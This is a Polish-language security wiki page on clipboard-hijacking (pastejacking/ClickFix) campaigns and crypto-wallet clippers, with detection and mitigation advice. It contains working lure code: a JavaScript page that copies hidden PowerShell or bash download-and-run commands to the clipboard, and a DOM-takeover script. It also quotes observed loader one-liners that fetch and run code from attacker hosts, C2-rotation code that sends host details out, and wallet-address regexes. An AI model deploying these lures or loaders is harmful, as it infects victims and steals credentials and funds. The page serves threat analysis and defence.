# <span class="translation-source-anchor" id="clipboard-hijacking-pastejacking-attacks"></span>Ataki przejmowania schowka (pastejacking)

{{#include ../../banners/hacktricks-training.md}}

> „Nigdy nie wklejaj niczego, czego samodzielnie nie skopiowałeś” – stara, ale wciąż aktualna rada

## <span class="translation-source-anchor" id="overview"></span>Omówienie

Przejmowanie schowka – znane również jako *pastejacking* – wykorzystuje fakt, że użytkownicy rutynowo kopiują i wklejają polecenia, nie sprawdzając ich treści. Złośliwa strona internetowa (lub dowolne środowisko obsługujące JavaScript, takie jak aplikacja Electron lub aplikacja desktopowa) programowo umieszcza kontrolowany przez atakującego tekst w schowku systemowym. Ofiary są nakłaniane, zwykle za pomocą starannie opracowanych instrukcji wykorzystujących socjotechnikę, do naciśnięcia **Win + R** (okno Uruchamianie), **Win + X** (menu szybkiego dostępu / PowerShell) lub otwarcia terminala i *wklejenia* zawartości schowka, co natychmiast wykonuje dowolne polecenia.

Ponieważ **nie jest pobierany żaden plik ani otwierany żaden załącznik**, technika ta omija większość zabezpieczeń poczty e-mail i treści internetowych, które monitorują załączniki, makra lub bezpośrednie wykonywanie poleceń. Dlatego atak ten jest popularny w kampaniach phishingowych rozpowszechniających powszechnie dostępne rodziny złośliwego oprogramowania, takie jak NetSupport RAT, loader Latrodectus czy Lumma Stealer.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="wallet-address-replacement-clippers"></span>Podmieniające adresy portfeli schowkowe clippery

Inny wariant **przejmowania schowka** wcale nie wkleja poleceń: czeka, aż ofiara skopiuje **adres portfela kryptowalutowego**, a następnie po cichu podmienia go na adres kontrolowany przez atakującego tuż przed wklejeniem. Jest to szczególnie skuteczne w przypadku długich formatów adresów portfeli, ponieważ użytkownicy często sprawdzają tylko pierwsze i ostatnie znaki.<sup>[[8]](#references)</sup>

Typowe cechy obserwowane w rzeczywistych atakach:
- **Cienki loader + zagnieżdżony payload**: widoczna aplikacja/plik exe wygląda jak legalne narzędzie handlowe lub służące do „zarabiania”, podczas gdy właściwy clipper jest ukryty głębiej w pakiecie (na przykład loader .NET uruchamia zagnieżdżony payload w Rust).
- **Podmiana oparta na wyrażeniach regularnych**: złośliwe oprogramowanie dopasowuje ciągi takie jak `bc1...`, `1...`, `3...`, `0x...`, `addr1...`, `DdzFF...`, `ltc...`, `T...`, `r...`, a nawet ogólne ciągi **44-znakowe, podobne do adresów Solany** , i zastępuje je adresami portfeli kontrolowanymi przez atakujących.
- **Rotacja adresów portfeli na dużą skalę**: współczesne próbki dla systemu Windows mogą zawierać po **tysiące** zastępczych adresów portfeli dla każdej waluty zamiast jednego stałego adresu, co ogranicza utratę reputacji adresu po każdej kradzieży.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="windows-clipper-flow"></span>Przebieg działania clippera w systemie Windows

Typowa implementacja to ukryte okno zarejestrowane za pomocą **`AddClipboardFormatListener`**. Przy każdej aktualizacji schowka złośliwe oprogramowanie zwykle wywołuje:<sup>[[8]](#references)</sup>
- **`OpenClipboard`** → uzyskanie dostępu do bieżących danych schowka.
- **`GetClipboardData`** → odczyt tekstu.
- **`EmptyClipboard`** + **`SetClipboardData`** → zastąpienie ciągu z adresem portfela wartością atakującego.

Minimalne wyrażenia regularne używane do wyszukiwania, często spotykane w clipperach:

```regex
\b(bc1)[A-Za-z0-9]{26,45}\b
\b(1)[A-Za-z0-9]{26,35}\b
\b(3)[A-Za-z0-9]{26,35}\b
\b(0x)[A-Za-z0-9]{40,46}\b
\b(addr1)[A-Za-z0-9]{26,108}\b
\b[A-Za-z0-9]{44}\b
```

Do uzyskania efektu wystarczy utrwalanie na poziomie użytkownika. Zaobserwowano między innymi następujący schemat:<sup>[[8]](#references)</sup>
- Skopiuj payload do **`%APPDATA%\silke\silke.exe`**
- Utwórz plik LNK w **folderze Autostart** w lokalizacji `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\`

Pomysły na wykrywanie:
- Procesy, które nieustannie wywołują interfejsy API schowka, a jednocześnie zapisują dane w `%APPDATA%` i folderze **Autostart** użytkownika.
- Utworzenie nowego pliku LNK/pliku wykonywalnego, a następnie nadpisywanie adresów portfeli w schowku.
- Archiwa lub pakiety fałszywego oprogramowania zawierające wiele nieużywanych plików oraz mały program uruchamiający, który uruchamia zagnieżdżony plik binarny.

### <span class="translation-source-anchor" id="macos-social-engineered-quarantine-removal--launchagent-persistence"></span>Socjotechniczne usuwanie kwarantanny w macOS + trwałość za pomocą LaunchAgent

W systemie macOS niektóre kampanie dostarczają narzędzie pomocnicze **`unlocker.command`** i instruują ofiarę, by kliknęła prawym przyciskiem myszy → **Otwórz** , jeśli Gatekeeper informuje, że aplikacja jest uszkodzona lub pochodzi od niezidentyfikowanego dewelopera. Skrypt po prostu usuwa atrybut kwarantanny i uruchamia znajdujący się obok plik `.app`:<sup>[[8]](#references)</sup>

```bash
/usr/bin/xattr -cr "$chosen"
/usr/bin/open "$chosen"
```

To **nie** jest luka w zabezpieczeniach Gatekeepera, lecz **socjotechniczne obejście kwarantanny** , które wykorzystuje fakt, że decyzje Gatekeepera zależą od atrybutu rozszerzonego `com.apple.quarantine`.<sup>[[8]](#references)</sup>

Po uruchomieniu złodziej schowka może zapewnić sobie trwałość na koncie bieżącego użytkownika, zapisując:<sup>[[8]](#references)</sup>
- **`~/launch.sh`** – skrypt opakowujący
- **`~/Library/LaunchAgents/com.example..plist`** – LaunchAgent z ustawieniami `RunAtLoad` i `KeepAlive`

Przydatnym szczegółem z punktu widzenia obrony jest to, że niektóre próbki implementują **samoczynnie naprawiający się mechanizm nadzoru** , który co około 30 sekund ponownie zapisuje plik LaunchAgent i skrypt opakowujący. Jeśli najpierw usuniesz plik plist, **nie kończąc działania uruchomionego procesu**, złośliwe oprogramowanie może natychmiast odtworzyć ten plik.<sup>[[8]](#references)</sup> Bezpieczna kolejność usuwania:
1. Zakończ działanie aktywnego procesu złodzieja schowka.
2. Wyładuj i usuń plik plist LaunchAgent.
3. Usuń `~/launch.sh` i skopiowany ładunek.

### <span class="translation-source-anchor" id="delivery-note-fake-reputation-as-a-force-multiplier"></span>Informacja o sposobie dostarczania: fałszywa reputacja jako mnożnik siły

W przypadku tej rodziny złośliwe oprogramowanie może być technicznie proste, podczas gdy główny ciężar spoczywa na **warstwie dystrybucji** : fałszywe gwiazdki i rozwidlenia na GitHubie, recenzje i pobrania z SourceForge, komentarze i wyświetlenia samouczków na YouTube, a także pozornie nieszkodliwe komentarze i głosy w VirusTotal służą do tego, by przed uruchomieniem plik binarny wydawał się godny zaufania.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="forced-copy-buttons-and-hidden-payloads-macos-one-liners"></span>Wymuszanie użycia przycisków kopiowania i ukryte ładunki (jednowierszowe polecenia w macOS)

Niektóre złodzieje informacji w macOS klonują strony instalacyjne (np. Homebrew) i **wymuszają użycie przycisku „Kopiuj”** , aby użytkownicy nie mogli zaznaczyć tylko widocznego tekstu. Zawartość schowka obejmuje oczekiwane polecenie instalacyjne oraz dołączony ładunek zakodowany w Base64 (np. `...; echo <b64> | base64 -d | sh`), więc pojedyncze wklejenie uruchamia oba elementy, podczas gdy interfejs ukrywa dodatkowy etap.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="javascript-proof-of-concept"></span>Proof of concept w JavaScript

```html
<!-- Any user interaction (click) is enough to grant clipboard write permission in modern browsers -->
<button id="fix" onclick="copyPayload()">Fix the error</button>
<script>
function copyPayload() {
  const payload = `powershell -nop -w hidden -enc <BASE64-PS1>`; // hidden PowerShell one-liner
  navigator.clipboard.writeText(payload)
    .then(() => alert('Now press  Win+R , paste and hit Enter to fix the problem.'));
}
</script>
```

Starsze kampanie używały `document.execCommand('copy')`, a nowsze polegają na asynchronicznym **API schowka** (`navigator.clipboard.writeText`).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="the-clickfix--clearfake-flow"></span>Przebieg ClickFix / ClearFake

1. Użytkownik odwiedza stronę podszywającą się pod inną (typosquatting) lub przejętą (np. `docusign.sa[.]com`)
2. Wstrzyknięty kod JavaScript **ClearFake** wywołuje pomocniczą funkcję `unsecuredCopyToClipboard()`, która po cichu zapisuje w schowku zakodowany w Base64 jednowierszowy skrypt PowerShell.
3. Instrukcje HTML mówią ofierze: *„Naciśnij **Win + R**, wklej polecenie i naciśnij Enter, aby rozwiązać problem.”*
4. `powershell.exe` uruchamia się i pobiera archiwum zawierające legalny plik wykonywalny oraz złośliwą bibliotekę DLL (klasyczne sideloading DLL).
5. Program ładujący odszyfrowuje kolejne etapy, wstrzykuje kod powłoki i ustanawia trwałość działania (np. zaplanowane zadanie) – ostatecznie uruchamiając NetSupport RAT / Latrodectus / Lumma Stealer.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="example-netsupport-rat-chain"></span>Przykładowy łańcuch infekcji NetSupport RAT

```powershell
powershell -nop -w hidden -enc <Base64>
# ↓ Decodes to:
Invoke-WebRequest -Uri https://evil.site/f.zip -OutFile %TEMP%\f.zip ;
Expand-Archive %TEMP%\f.zip -DestinationPath %TEMP%\f ;
%TEMP%\f\jp2launcher.exe             # Sideloads msvcp140.dll
```

* `jp2launcher.exe` (legalny Java WebStart) wyszukuje w swoim katalogu plik `msvcp140.dll`.
* Złośliwa biblioteka DLL dynamicznie rozwiązuje adresy API za pomocą **GetProcAddress**, pobiera dwa pliki binarne (`data_3.bin`, `data_4.bin`) za pomocą **curl.exe** i odszyfrowuje je przy użyciu kroczącego klucza XOR `"https://google.com/"`, wstrzykuje końcowy kod powłoki i rozpakowuje **client32.exe** (NetSupport RAT) do katalogu `C:\ProgramData\SecurityCheck_v1\`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="latrodectus-loader"></span>Program ładujący Latrodectus

```
powershell -nop -enc <Base64>  # Cloud Identificator: 2031
```

1. Pobiera plik `la.txt` za pomocą **curl.exe**
2. Uruchamia skrypt pobierający JScript w **cscript.exe**
3. Pobiera ładunek MSI → umieszcza `libcef.dll` obok podpisanej aplikacji → sideloading DLL → kod powłoki → Latrodectus.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="lumma-stealer-via-mshta"></span>Lumma Stealer za pośrednictwem MSHTA

```
mshta https://iplogger.co/xxxx =+\\xxx
```

Wywołanie **mshta** uruchamia ukryty skrypt PowerShell, który pobiera `PartyContinued.exe` i rozpakowuje `Boat.pst` (CAB), odtwarza `AutoIt3.exe` za pomocą `extrac32` i łączenia plików, a następnie uruchamia skrypt `.a3x`, który wykrada dane logowania do przeglądarki i wysyła je do `sumeriavgv.digital`.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="clickfix-clipboard--powershell--js-eval--startup-lnk-with-rotating-c2-purehvnc"></span>ClickFix: schowek → PowerShell → JS eval → skrót LNK w autostarcie z rotującym C2 (PureHVNC)

Niektóre kampanie ClickFix całkowicie pomijają pobieranie plików i instruują ofiary, by wkleiły jednowierszowe polecenie pobierające i uruchamiające JavaScript za pośrednictwem WSH, zapewniające trwałość działania i codzienną rotację C2. Przykładowy zaobserwowany łańcuch:<sup>[[3]](#references)</sup>

```powershell
powershell -c "$j=$env:TEMP+'\a.js';sc $j 'a=new 
ActiveXObject(\"MSXML2.XMLHTTP\");a.open(\"GET\",\"63381ba/kcilc.ellrafdlucolc//:sptth\".split(\"\").reverse().join(\"\"),0);a.send();eval(a.responseText);';wscript $j" Prеss Entеr
```

Najważniejsze cechy
- Zaciemniony adres URL jest odwracany w czasie wykonywania, aby utrudnić pobieżną analizę.
- JavaScript zapewnia sobie trwałość działania za pomocą skrótu LNK w autostarcie (WScript/CScript) i wybiera C2 na podstawie bieżącego dnia, umożliwiając szybką rotację domen.<sup>[[3]](#references)</sup>

Minimalny fragment JS służący do rotacji adresów C2 w zależności od daty:<sup>[[3]](#references)</sup>
```js
function getURL() {
    var C2_domain_list = ['stathub.quest','stategiq.quest','mktblend.monster','dsgnfwd.xyz','dndhub.xyz'];
    var current_datetime = new Date().getTime();
    var no_days = getDaysDiff(0, current_datetime);
    return 'https://'
        + getListElement(C2_domain_list, no_days)
        + '/Y/?t=' + current_datetime
        + '&v=5&p=' + encodeURIComponent(user_name + '_' + pc_name + '_' + first_infection_datetime);
}
```

Kolejny etap często wdraża program ładujący, który ustanawia trwałość działania i pobiera RAT (np. PureHVNC), często przypinając TLS do zakodowanego na stałe certyfikatu i dzieląc ruch na fragmenty.<sup>[[3]](#references)</sup>

Pomysły na wykrywanie specyficzne dla tego wariantu
- Drzewo procesów: `explorer.exe` → `powershell.exe -c` → `wscript.exe <temp>\a.js` (lub `cscript.exe`).
- Artefakty autostartu: plik LNK w `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` uruchamiający WScript/CScript ze ścieżką do pliku JS w `%TEMP%`/`%APPDATA%`.
- Dane telemetryczne rejestru/RunMRU i wiersza poleceń zawierające `.split('').reverse().join('')` lub `eval(a.responseText)`.
- Powtarzające się polecenia `powershell -NoProfile -NonInteractive -Command -` z dużymi danymi wejściowymi stdin, aby przekazywać długie skrypty bez długich wierszy poleceń.
- Zaplanowane zadania, które następnie uruchamiają LOLBiny, takie jak `regsvr32 /s /i:--type=renderer "%APPDATA%\Microsoft\SystemCertificates\<name>.dll"`, pod nazwą lub ścieżką zadania przypominającą aktualizator (np. `\GoogleSystem\GoogleUpdater`).

Polowanie na zagrożenia
- Nazwy hostów C2 i adresy URL zmieniające się codziennie, zgodnie ze wzorcem `.../Y/?t=<epoch>&v=5&p=<encoded_user_pc_firstinfection>`.
- Koreluj zdarzenia zapisu do schowka, po których następuje wklejenie za pomocą Win+R, a następnie natychmiastowe uruchomienie `powershell.exe`.

Zespoły blue team mogą łączyć dane telemetryczne dotyczące schowka, tworzenia procesów i rejestru, aby wykrywać nadużycia pastejackingu:

* Rejestr systemu Windows: `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` przechowuje historię poleceń **Win + R** — szukaj nietypowych wpisów zakodowanych w Base64 lub zaciemnionych.
* Zdarzenie zabezpieczeń o identyfikatorze **4688** (utworzenie procesu), w którym `ParentImage` == `explorer.exe`, a `NewProcessName` należy do zbioru { `powershell.exe`, `wscript.exe`, `mshta.exe`, `curl.exe`, `cmd.exe` }.
* Zdarzenie o identyfikatorze **4663** dotyczące utworzenia plików w lokalizacji `%LocalAppData%\Microsoft\Windows\WinX\` lub folderach tymczasowych tuż przed podejrzanym zdarzeniem 4688.
* Czujniki EDR monitorujące schowek (jeśli są dostępne) — koreluj zdarzenie `Clipboard Write` z natychmiastowym uruchomieniem nowego procesu PowerShell.

## <span class="translation-source-anchor" id="iuam-style-verification-pages-clickfix-generator-clipboard-copy-to-console--os-aware-payloads"></span>Strony weryfikacyjne w stylu IUAM (ClickFix Generator): kopiowanie ze schowka do konsoli + ładunki dostosowane do systemu operacyjnego

Najnowsze kampanie masowo tworzą fałszywe strony weryfikacyjne CDN/przeglądarki („Just a moment…”, w stylu IUAM), które nakłaniają użytkowników do kopiowania poleceń dostosowanych do systemu operacyjnego ze schowka do natywnych konsol. W ten sposób wykonywanie kodu zostaje przeniesione poza piaskownicę przeglądarki, a atak działa zarówno w systemie Windows, jak i macOS.<sup>[[4]](#references)</sup>

Najważniejsze cechy stron generowanych przez narzędzie
- Wykrywanie systemu operacyjnego za pomocą `navigator.userAgent` w celu dostosowania ładunków (Windows PowerShell/CMD lub Terminal macOS). Opcjonalne strony-wabiki lub puste działania dla nieobsługiwanych systemów, aby zachować pozory.
- Automatyczne kopiowanie do schowka po nieszkodliwych działaniach w interfejsie (zaznaczenie pola wyboru/kopiowanie), podczas gdy widoczny tekst może różnić się od zawartości schowka.
- Blokowanie urządzeń mobilnych i wyskakujące okno z instrukcjami krok po kroku: Windows → Win+R→wklej→Enter; macOS → otwórz Terminal→wklej→Enter.
- Opcjonalne zaciemnianie kodu i jednoplikowy wstrzykiwacz, który zastępuje DOM zaatakowanej witryny interfejsem weryfikacyjnym stylizowanym za pomocą Tailwind (bez konieczności rejestrowania nowej domeny).<sup>[[4]](#references)</sup>

Przykład: rozbieżność zawartości schowka + rozgałęzienie zależne od systemu operacyjnego
```html
<div class="space-y-2">
  <label class="inline-flex items-center space-x-2">
    <input id="chk" type="checkbox" class="accent-blue-600"> <span>I am human</span>
  </label>
  <div id="tip" class="text-xs text-gray-500">If the copy fails, click the checkbox again.</div>
</div>
<script>
const ua = navigator.userAgent;
const isWin = ua.includes('Windows');
const isMac = /Mac|Macintosh|Mac OS X/.test(ua);
const psWin = `powershell -nop -w hidden -c "iwr -useb https://example[.]com/cv.bat|iex"`;
const shMac = `nohup bash -lc 'curl -fsSL https://example[.]com/p | base64 -d | bash' >/dev/null 2>&1 &`;
const shown = 'copy this: echo ok';            // benign-looking string on screen
const real = isWin ? psWin : (isMac ? shMac : 'echo ok');

function copyReal() {
  // UI shows a harmless string, but clipboard gets the real command
  navigator.clipboard.writeText(real).then(()=>{
    document.getElementById('tip').textContent = 'Now press Win+R (or open Terminal on macOS), paste and hit Enter.';
  });
}

document.getElementById('chk').addEventListener('click', copyReal);
</script>
```

Utrzymanie początkowego uruchomienia w systemie macOS
- Użyj `nohup bash -lc '<fetch | base64 -d | bash>' >/dev/null 2>&1 &`, aby wykonanie było kontynuowane po zamknięciu terminala, ograniczając widoczne ślady.<sup>[[4]](#references)</sup>

Przejęcie strony w miejscu w zaatakowanych witrynach
```html
<script>
(async () => {
  const html = await (await fetch('https://attacker[.]tld/clickfix.html')).text();
  document.documentElement.innerHTML = html;                 // overwrite DOM
  const s = document.createElement('script');
  s.src = 'https://cdn.tailwindcss.com';                     // apply Tailwind styles
  document.head.appendChild(s);
})();
</script>
```

Pomysły na wykrywanie i threat hunting specyficzne dla przynęt w stylu IUAM
- Sieć: strony wiążące Clipboard API z widżetami weryfikacyjnymi; rozbieżność między wyświetlanym tekstem a zawartością schowka; rozgałęzianie `navigator.userAgent`; Tailwind + wymiana treści strony jednostronicowej w podejrzanych kontekstach.
- Punkt końcowy Windows: `explorer.exe` → `powershell.exe`/`cmd.exe` krótko po interakcji w przeglądarce; instalatory batch/MSI uruchamiane z `%TEMP%`.
- Punkt końcowy macOS: Terminal/iTerm uruchamiające `bash`/`curl`/`base64 -d` z `nohup` w pobliżu zdarzeń przeglądarki; zadania działające w tle, które przetrwają zamknięcie terminala.
- Koreluj historię Win+R w `RunMRU` i zapisy do schowka z późniejszym tworzeniem procesów konsoli.

Zobacz także: techniki wspomagające

{{#ref}}
clone-a-website.md
{{#endref}}

{{#ref}}
homograph-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="2026-fake-captcha--clickfix-evolutions-clearfake-scarlet-goldfinch"></span>Ewolucja fałszywych CAPTCHA / ClickFix w 2026 r. (ClearFake, Scarlet Goldfinch)

- ClearFake nadal infekuje witryny WordPress i wstrzykuje JavaScript loadera, który łączy się z zewnętrznymi hostami (Cloudflare Workers, GitHub/jsDelivr), a nawet wykonuje wywołania blockchainowego „etherhiding” (np. żądania POST do punktów końcowych API Binance Smart Chain, takich jak `bsc-testnet.drpc[.]org`), aby pobrać aktualną logikę przynęty. Najnowsze nakładki często wykorzystują fałszywe CAPTCHA, które instruują użytkowników, by skopiowali/wkleili pojedynczą komendę (T1204.004), zamiast cokolwiek pobierać.<sup>[[6]](#references)</sup>
- Coraz częściej wstępne wykonanie jest delegowane do podpisanych hostów skryptów/LOLBAS. W łańcuchach z stycznia 2026 r. wcześniejsze użycie `mshta` zastąpiono wbudowanym `SyncAppvPublishingServer.vbs`, uruchamianym przez `WScript.exe` z argumentami przypominającymi składnię PowerShell, zawierającymi aliasy/wieloznaczniki do pobierania zdalnej zawartości:<sup>[[6]](#references)</sup>

```cmd
"C:\WINDOWS\System32\WScript.exe" "C:\WINDOWS\system32\SyncAppvPublishingServer.vbs" "n;&(gal i*x)(&(gcm *stM*) 'cdn.jsdelivr[.]net/gh/grading-chatter-dock73/vigilant-bucket-gui/p1lot')"
```

  - `SyncAppvPublishingServer.vbs` jest podpisany i zwykle używany przez App-V; w połączeniu z `WScript.exe` i nietypowymi argumentami (aliasy `gal`/`gcm`, polecenia cmdlet z wieloznacznikami, adresy URL jsDelivr) staje się etapem LOLBAS o wysokiej wartości sygnału w przypadku ClearFake.<sup>[[6]](#references)</sup>
- W lutym 2026 r. ładunki fałszywych CAPTCHA ponownie przeszły na czyste mechanizmy pobierania PowerShell. Dwa aktywne przykłady:<sup>[[6]](#references)</sup>

```powershell
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -c iex(irm 158.94.209[.]33 -UseBasicParsing)
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w h -c "$w=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$w.Open('GET','https[:]//cdn[.]jsdelivr[.]net/gh/www1day7/msdn/fase32',0);$w.Send();$f=$env:TEMP+'\FVL.ps1';$w.ResponseText>$f;powershell -w h -ep bypass -f $f"
```

  - Pierwszy łańcuch pobiera kod do pamięci za pomocą `iex(irm ...)`; drugi przygotowuje etap za pomocą `WinHttp.WinHttpRequest.5.1`, zapisuje tymczasowy plik `.ps1`, a następnie uruchamia go z `-ep bypass` w ukrytym oknie.<sup>[[6]](#references)</sup>

Wskazówki dotyczące wykrywania/threat huntingu tych wariantów
- Łańcuch procesów: przeglądarka → `explorer.exe` → `wscript.exe ...SyncAppvPublishingServer.vbs` lub mechanizmy pobierania PowerShell, bezpośrednio po zapisach do schowka/Win+R.
- Słowa kluczowe w wierszu poleceń: `SyncAppvPublishingServer.vbs`, `WinHttp.WinHttpRequest.5.1`, `-UseBasicParsing`, `%TEMP%\FVL.ps1`, domeny jsDelivr/GitHub/Cloudflare Worker lub wzorce surowych adresów IP `iex(irm ...)`.
- Sieć: ruch wychodzący do hostów CDN Worker lub punktów końcowych blockchain RPC z hostów skryptów/PowerShell krótko po przeglądaniu stron.
- Pliki/rejestr: tworzenie tymczasowych plików `.ps1` w `%TEMP%` oraz wpisy RunMRU zawierające te jednolinijkowe komendy; blokuj/zgłaszaj użycie podpisanych skryptów LOLBAS (WScript/cscript/mshta) z zewnętrznymi adresami URL lub zaciemnionymi ciągami aliasów.

## <span class="translation-source-anchor" id="june-2026-clickfix-tradecraft-paste-telemetry-fake-verification-comments-and-lolbin-chaining"></span>Taktyki ClickFix z czerwca 2026 r.: telemetria wklejania, komentarze fałszywej weryfikacji i łączenie LOLBinów

Najnowsza telemetria Red Canary wskazuje, że stabilnym wskaźnikiem **nie jest jedna konkretna komenda**, lecz połączenie **wklejania i uruchamiania z udziałem użytkownika**, **zaufanych interpreterów/LOLBins**, **zaciemnionych flag**, **zdalnego pobierania**, oraz **natychmiastowego wykonania**.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="notable-operator-patterns"></span>Charakterystyczne wzorce działań operatorów

- **Telemetria potwierdzająca wklejenie**: niektóre ładunki wywołują `curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST ... /api/metrics/run?event=pasted` przed właściwym etapem. Potwierdza to interakcję użytkownika, a jednocześnie zapewnia krótki i dyskretny przebieg.
- **Fałszywe komentarze weryfikacyjne**: Jednowierszowe polecenia PowerShell mogą dopisywać ciągi, takie jak `# Security check ✔️ I'm not a robot Verification ID: 138105`, dzięki czemu po wklejeniu do historii Uruchamiania / `cmd.exe` / PowerShell polecenie nadal wygląda na związane z CAPTCHA.
- **Dynamiczne rekonstruowanie URL-a**: `iex(irm(('ccud'+'mcx')+('.x'+'yz/u')))` pozwala uniknąć umieszczania stałego URL-a w wierszu poleceń, a jednocześnie pobierać i wykonywać kod w pamięci.
- **Uruchamianie podszywającego się instalatora**: `"C:\WINDOWS\system32\msIeXec.exe" -PAcKᵃGE http://... /Q` wykorzystuje nietypową wielkość liter i znaki przypominające znaki Unicode we flagach, aby omijać proste mechanizmy wykrywania, a jednocześnie przypominać `msiexec.exe`.
- **Łańcuchy LOLBin z maskowaniem znakami daszka**: `cmd.exe` może ukrywać słowa kluczowe za pomocą znaków ucieczki `^` (`s^t^a^r^t`, `^c^u^r^l^`, `^m^s^h^t^a^`), uruchamiać zagnieżdżoną powłokę w trybie zminimalizowanym i zapisywać zawartość atakującego pod nieszkodliwym rozszerzeniem, takim jak `.pdf`, a następnie wykonywać ją za pomocą `mshta`.<sup>[[7]](#references)</sup>
## <span class="translation-source-anchor" id="mitigations"></span>Środki zaradcze

1. Zabezpieczenia przeglądarki – wyłącz zapis do schowka (`dom.events.asyncClipboard.clipboardItem` itp.) lub wymagaj działania użytkownika.
2. Świadomość bezpieczeństwa – ucz użytkowników, aby *wpisywali* poufne polecenia lub najpierw wklejali je do edytora tekstu.
3. Tryb języka ograniczonego PowerShell / zasady wykonywania + kontrola aplikacji, aby blokować dowolne polecenia jednowierszowe.
4. Kontrola sieci – blokuj połączenia wychodzące z domenami pastejackingowymi i domenami C2 złośliwego oprogramowania.

## <span class="translation-source-anchor" id="related-tricks"></span>Powiązane sztuczki

* **Przejmowanie zaproszeń na Discorda** często wykorzystuje tę samą metodę ClickFix, gdy użytkownicy zostaną zwabieni na złośliwy serwer:
  
{{#ref}}
  discord-invite-hijacking.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Napraw kliknięcie: zapobieganie atakom typu ClickFix](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/)
- [2] [Proof of concept pastejackingu – GitHub](https://github.com/dxa4481/Pastejacking)
- [3] [Check Point Research – Pod czystą kurtyną: od RAT-a przez buildera po programistę](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [4] [Fabryka ClickFix: pierwsze ujawnienie generatora IUAM ClickFix](https://unit42.paloaltonetworks.com/clickfix-generator-first-of-its-kind/)
- [5] [2025 – rok infostealera](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [6] [Red Canary – wnioski wywiadowcze: luty 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-february-2026/)
- [7] [Red Canary – wnioski wywiadowcze: czerwiec 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-june-2026/)
- [8] [Check Point Research – od gwiazdek do pozytywnych ocen: fałszywa reputacja napędza złodzieja kryptowalut ze schowka](https://research.checkpoint.com/2026/from-stars-to-upvotes-fake-reputation-fueling-a-crypto-clipboard-hijacker/)

{{#include ../../banners/hacktricks-training.md}}
